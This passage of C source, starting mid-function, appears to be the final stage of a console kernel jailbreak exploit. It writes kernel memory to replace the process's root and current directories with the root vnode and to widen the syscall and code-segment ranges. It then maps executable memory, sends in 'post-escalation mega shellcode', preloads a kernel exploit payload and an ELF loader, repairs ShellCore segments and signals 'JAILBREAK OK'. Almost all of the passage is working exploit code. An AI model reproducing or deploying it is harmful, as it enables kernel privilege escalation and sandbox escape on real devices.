        uint64_t a[6]; uint32_t v[6];
        a[0]=fd_ptr+ro->filedesc.cdir;     v[0]=(uint32_t)(rootvnode & 0xFFFFFFFF);
        a[1]=fd_ptr+ro->filedesc.cdir+4;   v[1]=(uint32_t)((rootvnode >> 32) & 0xFFFFFFFF);
        a[2]=fd_ptr+ro->filedesc.rdir;     v[2]=(uint32_t)(rootvnode & 0xFFFFFFFF);
        a[3]=fd_ptr+ro->filedesc.rdir+4;   v[3]=(uint32_t)((rootvnode >> 32) & 0xFFFFFFFF);
        a[4]=fd_ptr+ro->filedesc.jdir;     v[4]=0;
        a[5]=fd_ptr+ro->filedesc.jdir+4;   v[5]=0;
        if (kwrite32_batch(o, a, v, 6) < 0) return -1;
    }
    {
        uint64_t a[5]; uint32_t v[5];
        a[0]=dynlib+dl->syscall_start;    v[0]=0;
        a[1]=dynlib+dl->syscall_start+4;  v[1]=0;
        a[2]=dynlib+dl->syscall_end;      v[2]=0xFFFFFFFF;
        a[3]=dynlib+dl->syscall_end+4;    v[3]=0xFFFFFFFF;
        a[4]=dynlib+dl->status;           v[4]=0;
        if (kwrite32_batch(o, a, v, 5) < 0) return -1;
    }
    {
        uint64_t a[4]; uint32_t v[4];
        a[0]=eboot_segs+dl->seg_addr;     v[0]=0;
        a[1]=eboot_segs+dl->seg_addr+4;   v[1]=0;
        a[2]=eboot_segs+dl->seg_size;     v[2]=0xFFFFFFFF;
        a[3]=eboot_segs+dl->seg_size+4;   v[3]=0xFFFFFFFF;
        if (kwrite32_batch(o, a, v, 4) < 0) return -1;
    }

    /* ── Post-escalation mega shellcode ── */
    const uint64_t PAGE = 0x4000;
    uint64_t allproc_addr = o->kbase + o->ko->allproc;

    SEND(bp_stage_jitshm_create(&_sc, &_r, PAGE, &_l));
    uint8_t q8[8]; if (rxn(o, q8, 8) < 0) return -1;
    int64_t sc_fd = (int64_t)bp_rle64(q8);
    if (sc_fd < 0) { send_done_halt(o, "POST_ESC JITSHM FAIL"); return -1; }

    SEND(bp_stage_mmap_fd(&_sc, &_r, PAGE, (int)sc_fd, 7, 1, &_l));
    if (rxn(o, q8, 8) < 0) return -1;
    uint64_t sc_base = bp_rle64(q8);
    if (sc_base == 0 || sc_base == 0xFFFFFFFFFFFFFFFFULL) {
        send_done_halt(o, "POST_ESC MMAP FAIL"); return -1;
    }

    /* Send post_esc shellcode. */
    size_t pe_len16 = (size_t)roundup(c->post_esc_len, 16);
    SEND(bp_stage_recv_into(&_sc, &_r, sc_base, pe_len16, &_l));
    dly(o, 50);
    if (send_padded(o, post_esc, c->post_esc_len) < 0) return -1;
    if (rxn(o, b4, 4) < 0) return -1;

    /* Pre-load kexp+elfldr into one RW staging mmap. */
    uint64_t kexp_pages = roundup(c->kexp_len, PAGE);
    uint64_t elfldr_pages = roundup(c->elfldr_len, PAGE);
    uint64_t staging_total = kexp_pages + elfldr_pages;
    SEND(bp_stage_mmap_fd(&_sc, &_r, staging_total, 0xFFFFFFFF, 3, 0x1002, &_l));
    if (rxn(o, q8, 8) < 0) return -1;
    uint64_t kexp_staging = bp_rle64(q8);
    uint64_t elfldr_staging = kexp_staging + kexp_pages;

    SEND(bp_stage_recv_into(&_sc, &_r, kexp_staging, staging_total, &_l));
    dly(o, 50);
    if (txr(o, c->kexp, c->kexp_len) < 0) return -1;
    if (send_zeros(o, (size_t)(kexp_pages - c->kexp_len)) < 0) return -1;
    if (txr(o, c->elfldr, c->elfldr_len) < 0) return -1;
    if (send_zeros(o, (size_t)(elfldr_pages - c->elfldr_len)) < 0) return -1;
    if (rxn(o, b4, 4) < 0) return -1;

    /* Resolve numeric MIBs from OID structs. */
    uint64_t oid_b_kind = o->kbase + ro->oid_b.kind;
    uint64_t oid_b_arg1 = o->kbase + ro->oid_b.arg1;
    uint64_t oid_a_kind = o->kbase + ro->oid_a.kind;
    uint64_t oid_a_arg1 = o->kbase + ro->oid_a.arg1;
    uint64_t cpus_oid = o->kbase + ro->oid_a.kind - 0x1C;
    uint64_t maxcpus_oid = o->kbase + ro->oid_b.kind - 0x1C;
    uint32_t cpus_num, maxcpus_num, smp_num; uint64_t smp_oid;
    {
        uint64_t a[4] = { cpus_oid + 0x18, maxcpus_oid + 0x18,
                          cpus_oid + 0x08, cpus_oid + 0x0C };
        uint32_t v[4]; if (kread32_batch(o, a, 4, v) < 0) return -1;
        cpus_num = v[0]; maxcpus_num = v[1];
        smp_oid = (uint64_t)v[2] | ((uint64_t)v[3] << 32);
    }
    { uint64_t a[1] = { smp_oid + 0x18 }; uint32_t v[1];
      if (kread32_batch(o, a, 1, v) < 0) return -1; smp_num = v[0]; }

    bp_mega2_in in; memset(&in, 0, sizeof(in));
    in.N = o->N; in.LC = o->LC; in.LK_base = o->LK; in.kbase = o->kbase;
    in.fd_ptr = fd_ptr; in.found_proc = found_proc; in.ucred = ucred;
    in.allproc_addr = allproc_addr;
    in.oid_c_kind_addr = oid_c_kind_addr; in.oid_c_arg1_addr = oid_c_arg1_addr;
    in.oid_b_kind = oid_b_kind; in.oid_b_arg1 = oid_b_arg1;
    in.oid_a_kind = oid_a_kind; in.oid_a_arg1 = oid_a_arg1;
    in.saved_oid_a_arg1[0] = saved_a[0]; in.saved_oid_a_arg1[1] = saved_a[1];
    in.saved_oid_b_arg1[0] = saved_b[0]; in.saved_oid_b_arg1[1] = saved_b[1];
    in.saved_oid_c_arg1[0] = saved_c[0]; in.saved_oid_c_arg1[1] = saved_c[1];
    in.mib_cpus[0]=1; in.mib_cpus[1]=(int32_t)smp_num; in.mib_cpus[2]=(int32_t)cpus_num; in.mib_cpus[3]=0;
    in.mib_maxcpus[0]=1; in.mib_maxcpus[1]=(int32_t)smp_num; in.mib_maxcpus[2]=(int32_t)maxcpus_num; in.mib_maxcpus[3]=0;
    in.mib_oidc[0]=(int32_t)ro->oid_c.mib[0]; in.mib_oidc[1]=(int32_t)ro->oid_c.mib[1];
    in.mib_oidc_len = 2;
    in.kexp_staging = kexp_staging; in.elfldr_staging = elfldr_staging;
    in.kexp_size = (uint32_t)c->kexp_len; in.elfldr_size = (uint32_t)c->elfldr_len;
    in.orig_ucred = orig_ucred;
    in.cleanup_ids = cleanup_ids; in.cleanup_n = cleanup_n;
    in.valid_aio_fds = valid_fds; in.aio_fds_n = valid_n;

    static uint8_t args[0x800];
    size_t args_len = bp_relapse_pack_mega2_args(o->f, &in, args, sizeof(args));
    if (args_len == 0) return -1;

    uint64_t S = o->SCRATCH;
    uint64_t ARGS_ADDR = S + 0x0300;
    SEND(bp_stage_recv_into(&_sc, &_r, ARGS_ADDR, roundup(args_len, 16), &_l));
    dly(o, 20);
    if (send_padded(o, args, args_len) < 0) return -1;
    if (rxn(o, b4, 4) < 0) return -1;

    const uint64_t SC_STACK = 0x10000;
    SEND(bp_stage_mmap_fd(&_sc, &_r, SC_STACK, 0xFFFFFFFF, 3, 0x1002, &_l));
    if (rxn(o, q8, 8) < 0) return -1;
    uint64_t sc_stack_top = bp_rle64(q8) + SC_STACK;

    uint64_t result_abs_off = 0x160 + (uint64_t)cleanup_n * 4 + (uint64_t)valid_n * 4;
    SEND(bp_stage_call_shellcode(&_sc, &_r, sc_base + 0x1C0, ARGS_ADDR,
                                 result_abs_off, 0x38, sc_stack_top, &_l));
    uint8_t res[0x38]; if (rxt(o, res, 0x38, 120000) < 0) return -1;

    int32_t master_rd = (int32_t)bp_rle32(res + 0x00);
    int32_t master_wr = (int32_t)bp_rle32(res + 0x04);
    int32_t victim_rd = (int32_t)bp_rle32(res + 0x08);
    int32_t victim_wr = (int32_t)bp_rle32(res + 0x0C);
    int32_t sc_status = (int32_t)bp_rle32(res + 0x30);
    if (sc_status != 0) { send_done_halt(o, "MEGA SHELLCODE FAIL"); return -1; }

    /* ── ShellCore segment repair via crossed pipes ── */
    size_t rc_len16 = (size_t)roundup(c->post_repair_len, 16);
    SEND(bp_stage_recv_into(&_sc, &_r, sc_base + POST_RETURN_REPAIR_OFFSET, rc_len16, &_l));
    dly(o, 20);
    if (send_padded(o, c->post_repair, c->post_repair_len) < 0) return -1;
    if (rxn(o, b4, 4) < 0) return -1;

    uint8_t rargs[BP_REPAIR_ARGS_LEN];
    int32_t fds4[4] = { master_rd, master_wr, victim_rd, victim_wr };
    bp_relapse_pack_repair_args(o->LK + o->f->lk->read, o->LK + o->f->lk->write,
                                fds4, eboot_segs + dl->seg_addr, orig_seg_addr,
                                eboot_segs + dl->seg_size, orig_seg_size, rargs);
    SEND(bp_stage_recv_into(&_sc, &_r, ARGS_ADDR, roundup(BP_REPAIR_ARGS_LEN, 16), &_l));
    dly(o, 20);
    if (send_padded(o, rargs, BP_REPAIR_ARGS_LEN) < 0) return -1;
    if (rxn(o, b4, 4) < 0) return -1;

    SEND(bp_stage_call_shellcode(&_sc, &_r, sc_base + POST_RETURN_REPAIR_OFFSET,
                                 ARGS_ADDR, 0x40, 0x18, sc_stack_top, &_l));
    uint8_t rr[0x18]; if (rxt(o, rr, 0x18, 30000) < 0) return -1;
    int32_t repair_status = (int32_t)bp_rle32(rr + 0x00);
    uint64_t after_addr = bp_rle64(rr + 0x08);
    uint64_t after_size = bp_rle64(rr + 0x10);
    if (repair_status != 0 || after_addr != orig_seg_addr || after_size != orig_seg_size) {
        send_done_halt(o, "SHELLCORE SEGMENT RESTORE FAILED"); return -1;
    }

    if (send_done_halt(o, "JAILBREAK OK") < 0) return -1;
    uint8_t ack[4]; rxt(o, ack, 4, 10000);   /* best-effort DONE ack */
    return 0;
}
